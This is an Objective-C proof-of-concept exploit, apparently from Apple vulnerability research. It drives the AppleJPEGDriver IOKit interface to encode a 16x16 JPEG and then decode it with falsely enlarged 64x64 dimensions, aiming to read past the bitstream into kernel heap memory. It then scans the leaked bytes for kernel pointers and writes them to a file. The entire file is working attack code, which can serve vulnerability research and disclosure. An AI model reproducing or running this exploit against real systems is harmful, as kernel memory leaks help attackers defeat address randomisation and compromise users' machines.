/*
 * v047_encode_decode_leak.m — Kernel heap leak via encode→decode chain
 *
 * Step 1: Create small IOSurface (16x16), fill with known pattern
 * Step 2: JPEG encode 16x16 → produces valid JPEG bitstream in dest
 * Step 3: JPEG decode from the JPEG bitstream with LARGER dimensions
 *         → hardware reads past the bitstream into adjacent kernel heap
 * Step 4: Read decoded output → contains kernel heap data
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -O2 -fobjc-arc -o v047_encode_decode_leak v047_encode_decode_leak.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#import <CoreGraphics/CoreGraphics.h>
#import <ImageIO/ImageIO.h>
#import <UniformTypeIdentifiers/UniformTypeIdentifiers.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

int main() {
    printf("=== V-047 Encode→Decode Kernel Heap Leak ===\n\n");

    /* Create surfaces */
    NSDictionary *small = @{
        (id)kIOSurfaceWidth: @16, (id)kIOSurfaceHeight: @16,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    NSDictionary *large = @{
        (id)kIOSurfaceWidth: @64, (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };

    /* Source image — 16x16 with known pattern */
    IOSurfaceRef imgSurf = IOSurfaceCreate((__bridge CFDictionaryRef)small);
    IOSurfaceLock(imgSurf, 0, NULL);
    uint32_t *pixels = IOSurfaceGetBaseAddress(imgSurf);
    for (int i = 0; i < 16*16; i++)
        pixels[i] = 0xFF808080;  /* gray BGRA */
    IOSurfaceUnlock(imgSurf, 0, NULL);

    /* JPEG bitstream buffer — small surface to hold compressed data */
    IOSurfaceRef jpegSurf = IOSurfaceCreate((__bridge CFDictionaryRef)small);

    /* Decode output — large surface */
    IOSurfaceRef outSurf = IOSurfaceCreate((__bridge CFDictionaryRef)large);
    IOSurfaceLock(outSurf, 0, NULL);
    memset(IOSurfaceGetBaseAddress(outSurf), 0, IOSurfaceGetAllocSize(outSurf));
    IOSurfaceUnlock(outSurf, 0, NULL);

    uint32_t imgID = IOSurfaceGetID(imgSurf);
    uint32_t jpegID = IOSurfaceGetID(jpegSurf);
    uint32_t outID = IOSurfaceGetID(outSurf);

    printf("Image surface:  16x16, ID=%u\n", imgID);
    printf("JPEG buffer:    16x16, ID=%u\n", jpegID);
    printf("Output surface: 64x64, ID=%u\n\n", outID);

    /* Open driver */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { printf("Open failed: 0x%x\n", kr); return 1; }

    uint8_t input[4096], output[4096];

    /* ---- Step 1: Encode 16x16 image to JPEG ---- */
    printf("[Step 1] Encoding 16x16 image to JPEG...\n");
    memset(input, 0, sizeof(input));
    *(uint32_t*)(input + 0x00) = jpegID;   /* dest = JPEG buffer */
    *(uint32_t*)(input + 0x04) = 0x4000;   /* output buffer size */
    *(uint32_t*)(input + 0x08) = imgID;    /* source = image */
    *(uint32_t*)(input + 0x0c) = 80;       /* quality 80 */
    *(uint32_t*)(input + 0x14) = 16;       /* width */
    *(uint32_t*)(input + 0x18) = 16;       /* height */
    *(uint32_t*)(input + 0x1c) = 0;        /* subsample */
    *(uint64_t*)(input + 0x30) = 1;        /* IOSurface mode */

    size_t outsz = sizeof(output);
    kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input), output, &outsz);
    printf("  Encode sel 5: 0x%08x\n", kr);

    /* Try sel 3 (startEncoder non-Ext) too */
    memset(input, 0, 0x58);
    *(uint32_t*)(input + 0x00) = jpegID;
    *(uint32_t*)(input + 0x04) = 0x4000;
    *(uint32_t*)(input + 0x08) = imgID;
    *(uint32_t*)(input + 0x0c) = 80;
    *(uint32_t*)(input + 0x14) = 16;
    *(uint32_t*)(input + 0x18) = 16;
    *(uint32_t*)(input + 0x1c) = 0;
    *(uint64_t*)(input + 0x30) = 1;
    outsz = sizeof(output);
    kr = IOConnectCallStructMethod(conn, 3, input, 0x58, output, &outsz);
    printf("  Encode sel 3: 0x%08x\n", kr);

    /* Try without IOSurface mode (sel 3 with +0x30=0) */
    *(uint64_t*)(input + 0x30) = 0;
    outsz = sizeof(output);
    kr = IOConnectCallStructMethod(conn, 3, input, 0x58, output, &outsz);
    printf("  Encode sel 3 (no IOSurf): 0x%08x\n", kr);

    /* Check if JPEG buffer has data */
    IOSurfaceLock(jpegSurf, kIOSurfaceLockReadOnly, NULL);
    uint8_t *jpegData = IOSurfaceGetBaseAddress(jpegSurf);
    int jpegNonzero = 0;
    for (size_t i = 0; i < IOSurfaceGetAllocSize(jpegSurf); i++)
        if (jpegData[i]) jpegNonzero++;
    printf("  JPEG buffer: %d non-zero bytes\n", jpegNonzero);
    if (jpegNonzero > 0) {
        printf("  First 32 bytes: ");
        for (int i = 0; i < 32; i++) printf("%02x", jpegData[i]);
        printf("\n");
        if (jpegData[0] == 0xFF && jpegData[1] == 0xD8)
            printf("  *** VALID JPEG HEADER (FFD8) ***\n");
    }
    IOSurfaceUnlock(jpegSurf, kIOSurfaceLockReadOnly, NULL);

    /* ---- Step 2: Use ImageIO to create valid JPEG in the surface ---- */
    printf("\n[Step 2] Using ImageIO to create valid JPEG...\n");

    /* Create a CGImage from our pixel data */
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef ctx = CGBitmapContextCreate(NULL, 16, 16, 8, 64,
        cs, kCGImageAlphaPremultipliedFirst | kCGBitmapByteOrder32Little);
    /* Fill with gradient */
    for (int y = 0; y < 16; y++) {
        for (int x = 0; x < 16; x++) {
            CGContextSetRGBFillColor(ctx, x/16.0, y/16.0, 0.5, 1.0);
            CGContextFillRect(ctx, CGRectMake(x, y, 1, 1));
        }
    }
    CGImageRef img = CGBitmapContextCreateImage(ctx);

    /* Encode to JPEG via ImageIO */
    CFMutableDataRef jpegCFData = CFDataCreateMutable(NULL, 0);
    CGImageDestinationRef dest = CGImageDestinationCreateWithData(
        jpegCFData, CFSTR("public.jpeg"), 1, NULL);
    CGImageDestinationAddImage(dest, img, NULL);
    CGImageDestinationFinalize(dest);

    CFIndex jpegLen = CFDataGetLength(jpegCFData);
    const uint8_t *jpegBytes = CFDataGetBytePtr(jpegCFData);
    printf("  ImageIO JPEG: %ld bytes\n", (long)jpegLen);
    if (jpegLen > 0) {
        printf("  Header: %02x%02x%02x%02x\n",
               jpegBytes[0], jpegBytes[1], jpegBytes[2], jpegBytes[3]);
    }

    /* Copy JPEG data into the source IOSurface for decode */
    IOSurfaceLock(jpegSurf, 0, NULL);
    uint8_t *jpegBase = IOSurfaceGetBaseAddress(jpegSurf);
    size_t copyLen = jpegLen < IOSurfaceGetAllocSize(jpegSurf) ?
                     jpegLen : IOSurfaceGetAllocSize(jpegSurf);
    memcpy(jpegBase, jpegBytes, copyLen);
    IOSurfaceUnlock(jpegSurf, 0, NULL);
    printf("  Copied %zu bytes to JPEG IOSurface\n", copyLen);

    /* ---- Step 3: Decode with mismatched dimensions ---- */
    printf("\n[Step 3] Decoding JPEG with mismatched dimensions...\n");

    /* Decode 16x16 first (matching — should work) */
    memset(input, 0, sizeof(input));
    *(uint32_t*)(input + 0x00) = outID;    /* dest = large output */
    *(uint32_t*)(input + 0x04) = (uint32_t)jpegLen;
    *(uint32_t*)(input + 0x08) = jpegID;   /* source = JPEG buffer */
    *(uint32_t*)(input + 0x0c) = 80;
    *(uint32_t*)(input + 0x14) = 16;       /* match JPEG dimensions */
    *(uint32_t*)(input + 0x18) = 16;
    *(uint64_t*)(input + 0x30) = 1;

    outsz = sizeof(output);
    kr = IOConnectCallStructMethod(conn, 4, input, sizeof(input), output, &outsz);
    printf("  Decode 16x16: 0x%08x\n", kr);

    /* Check decoded output */
    IOSurfaceLock(outSurf, kIOSurfaceLockReadOnly, NULL);
    uint8_t *outBase = IOSurfaceGetBaseAddress(outSurf);
    int outNonzero = 0;
    for (size_t i = 0; i < IOSurfaceGetAllocSize(outSurf); i++)
        if (outBase[i]) outNonzero++;
    printf("  Output: %d non-zero bytes\n", outNonzero);
    if (outNonzero > 0) {
        printf("  First 32 bytes: ");
        for (int i = 0; i < 32; i++) printf("%02x", outBase[i]);
        printf("\n");
    }
    IOSurfaceUnlock(outSurf, kIOSurfaceLockReadOnly, NULL);

    /* Now decode with LARGER dimensions — DMA read overflow */
    printf("\n  Decoding 64x64 from 16x16 JPEG source...\n");
    IOSurfaceLock(outSurf, 0, NULL);
    memset(IOSurfaceGetBaseAddress(outSurf), 0, IOSurfaceGetAllocSize(outSurf));
    IOSurfaceUnlock(outSurf, 0, NULL);

    *(uint32_t*)(input + 0x14) = 64;  /* claim larger dimensions */
    *(uint32_t*)(input + 0x18) = 64;
    outsz = sizeof(output);
    kr = IOConnectCallStructMethod(conn, 4, input, sizeof(input), output, &outsz);
    printf("  Decode 64x64: 0x%08x\n", kr);

    IOSurfaceLock(outSurf, kIOSurfaceLockReadOnly, NULL);
    outBase = IOSurfaceGetBaseAddress(outSurf);
    outNonzero = 0;
    for (size_t i = 0; i < IOSurfaceGetAllocSize(outSurf); i++)
        if (outBase[i]) outNonzero++;
    printf("  Output: %d non-zero bytes (of %zu)\n",
           outNonzero, IOSurfaceGetAllocSize(outSurf));
    if (outNonzero > 0) {
        printf("  First 64 bytes: ");
        for (int i = 0; i < 64; i++) printf("%02x", outBase[i]);
        printf("\n");

        /* Check for kernel pointers */
        int ptrs = 0;
        for (size_t i = 0; i < IOSurfaceGetAllocSize(outSurf) - 7; i += 4) {
            uint64_t v = *(uint64_t*)(outBase + i);
            if ((v & 0xFFFF000000000000ULL) == 0xFFFFFE0000000000ULL) {
                if (ptrs < 5)
                    printf("  KERNEL PTR at +%zu: 0x%016llx\n", i, v);
                ptrs++;
            }
        }
        if (ptrs) printf("  Total kernel pointers: %d\n", ptrs);

        /* Save */
        int fd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-leak-output.bin",
                      O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (fd >= 0) {
            write(fd, outBase, IOSurfaceGetAllocSize(outSurf));
            close(fd);
        }
    }
    IOSurfaceUnlock(outSurf, kIOSurfaceLockReadOnly, NULL);

    IOServiceClose(conn);
    CFRelease(imgSurf); CFRelease(jpegSurf); CFRelease(outSurf);
    CFRelease(dest); CFRelease(jpegCFData);
    CGImageRelease(img); CGContextRelease(ctx); CGColorSpaceRelease(cs);
    return 0;
}
